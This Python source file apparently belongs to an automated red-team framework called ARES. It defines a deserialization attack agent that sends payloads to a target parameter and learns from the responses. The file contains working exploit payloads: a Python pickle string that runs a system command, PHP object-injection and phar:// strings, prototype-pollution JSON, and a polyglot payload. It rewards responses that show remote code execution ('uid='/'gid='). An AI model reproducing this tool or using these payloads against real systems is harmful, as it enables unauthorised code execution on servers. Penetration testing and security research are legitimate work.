"""ARES - Deserialization Specialist
Handles PHP unserialize, Java ObjectInputStream, Python pickle,
and .NET BinaryFormatter attacks. Understands gadget chains
and property-oriented programming.

State space: ~80 states (4 dimensions)
Action space: 10 techniques
"""

from __future__ import annotations
import base64

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)


class DeserSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'deser'
    SPECIALIST_NAME = 'Deserialization'
    ATTACK_CLASS = 'deserialization'

    AVAILABLE_ACTIONS = [
        'php_unserialize',        # O:8:"stdClass":0:{}
        'phar_wrapper',           # phar:// wrapper to trigger unserialize
        'java_ysoserial',         # Commons Collections gadget chain
        'java_custom_gadget',     # custom gadget for target framework
        'python_pickle',          # pickle.loads() RCE
        'dotnet_binary_formatter', # .NET BinaryFormatter gadget
        'probe_deserializer',     # detect which deserializer is in use
        'polyglot_payload',       # works across multiple deserializers
        'type_confusion',         # manipulate type hints
        'property_oriented_chain', # POP chain for target classes
    ]

    SEED_PAYLOADS = [
        'O:8:"stdClass":0:{}',
        'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==',  # Java serialized
        "cos\nsystem\n(S'id'\ntR.",  # Python pickle
        '{"__proto__":{"admin":true}}',  # Node.js prototype pollution
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'php_unserialize': 'O:8:"stdClass":1:{s:4:"exec";s:2:"id";}',
        'phar_wrapper': 'phar://uploads/evil.phar/test',
        'java_ysoserial': '',  # Generated dynamically
        'java_custom_gadget': '',
        'python_pickle': "cos\nsystem\n(S'id'\ntR.",
        'dotnet_binary_formatter': '',
        'probe_deserializer': 'a:1:{i:0;s:4:"test";}',
        'polyglot_payload': '{"__class__":"os","__init__":{"cmd":"id"}}',
        'type_confusion': 'O:1:"S":1:{s:4:"type";i:1;}',
        'property_oriented_chain': '',
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        language = self.specialty_knowledge.get('language', 'unk')
        deser_type = self.specialty_knowledge.get('deserializer', 'unk')
        gadget = self.specialty_knowledge.get('gadget_found', 'no')
        resp = self._last_response_type()
        return f'l{language}_d{deser_type}_g{gadget}_r{resp}'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'rce'
        if last.fitness_score >= 0.5: return 'partial'
        if last.fitness_score >= 0.2: return 'err'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, 'O:8:"stdClass":0:{}')

        lang = self.specialty_knowledge.get('language', '')

        # Build Python pickle RCE
        if technique == 'python_pickle':
            import pickle
            import os
            cmd = 'id'
            base = base64.b64encode(
                b"cos\nsystem\n(S'" + cmd.encode() + b"'\ntR."
            ).decode()

        # Adjust PHP POP chain with known classes
        if technique == 'property_oriented_chain' and lang == 'php':
            classes = self.specialty_knowledge.get('known_classes', [])
            if classes:
                cls = classes[0]
                base = f'O:{len(cls)}:"{cls}":1:{{s:4:"exec";s:2:"id";}}'

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'data'
        return Payload(
            type='deser', technique=technique, raw=base,
            target=ctx.target, param_name=param, delivery='body',
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # Full RCE
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Deserialization error with class info
        if 'unserialize' in body.lower() or '__wakeup' in body.lower():
            result.fitness_score = 0.6
            result.reward = 3.0
            result.learned_facts['language'] = 'php'
            result.learned_facts['deserializer'] = 'unserialize'
            # Extract class names from error
            import re
            classes = re.findall(r'class ["\'](\w+)["\']', body)
            if classes:
                result.learned_facts['known_classes'] = classes
            return result

        if 'ClassNotFoundException' in body or 'ObjectInputStream' in body:
            result.fitness_score = 0.5
            result.reward = 2.0
            result.learned_facts['language'] = 'java'
            result.learned_facts['deserializer'] = 'ObjectInputStream'
            return result

        if 'pickle' in body.lower() or 'unpickle' in body.lower():
            result.fitness_score = 0.5
            result.reward = 2.0
            result.learned_facts['language'] = 'python'
            result.learned_facts['deserializer'] = 'pickle'
            return result

        # Type error (close but wrong format)
        if status == 500 and any(w in body.lower() for w in ['type error', 'invalid', 'malformed']):
            result.fitness_score = 0.3
            result.reward = 0.5

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
